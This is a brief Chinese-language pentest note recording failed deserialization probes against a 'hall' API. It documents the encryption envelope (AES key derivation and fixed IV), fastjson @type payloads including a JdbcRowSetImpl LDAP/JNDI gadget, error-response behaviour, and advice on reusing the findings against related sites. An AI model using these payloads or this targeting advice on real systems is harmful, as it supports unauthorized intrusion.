# 结论（负面情报）
hall /hall/api 的 x-data-mode:chipher 信封（AES-128-CBC, ZeroPadding, IV=5421698523412578, key=md5(session_key+uid)[:16]）解密后的 JSON 解析层：
1) 严格 JSON：{"a": / {foo:1} / {'foo':'bar'} / {}xyz 一律 200/74B {"errorCode":41032006,"code":2006,"msg":"参数异常"}——无 fastjson 风格报错、无异常栈。
2) @type 无效：{"@type":"java.lang.Class"}、{"@type":"java.util.HashMap"}、{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://127.0.0.1:1/x","autoCommit":true} 的回包与 {} 基线除 time 逐字节同构（视为普通字段），未知字段与 30 位整数同样被忽略（lenient unknown props，Jackson 系特征）。
3) 无明文分支：去掉 x-data-mode 或改 plain → 2006；x-data-mode:chipher 配明文 body 时，body 被静默解成空对象/丢弃参数（directReportPcV1 明文 {"pageNum":1,"pageSize":1} → pageSize=0,totalRecords=0，加密同体 → totalRecords=29）。
4) 随机 action → 200/36B {"error_msg":"404 Route Not Found"}。成功响应加密、错误响应明文。

# 复用方式
任何同族 hall/siteCode 站点的「信封内多态反序列化」方向的意图可直接跳过；仅在网关换实现（新版本 hdrs/新信封）时才复测。若要做错误通道差分 oracle，记住错误包是明文。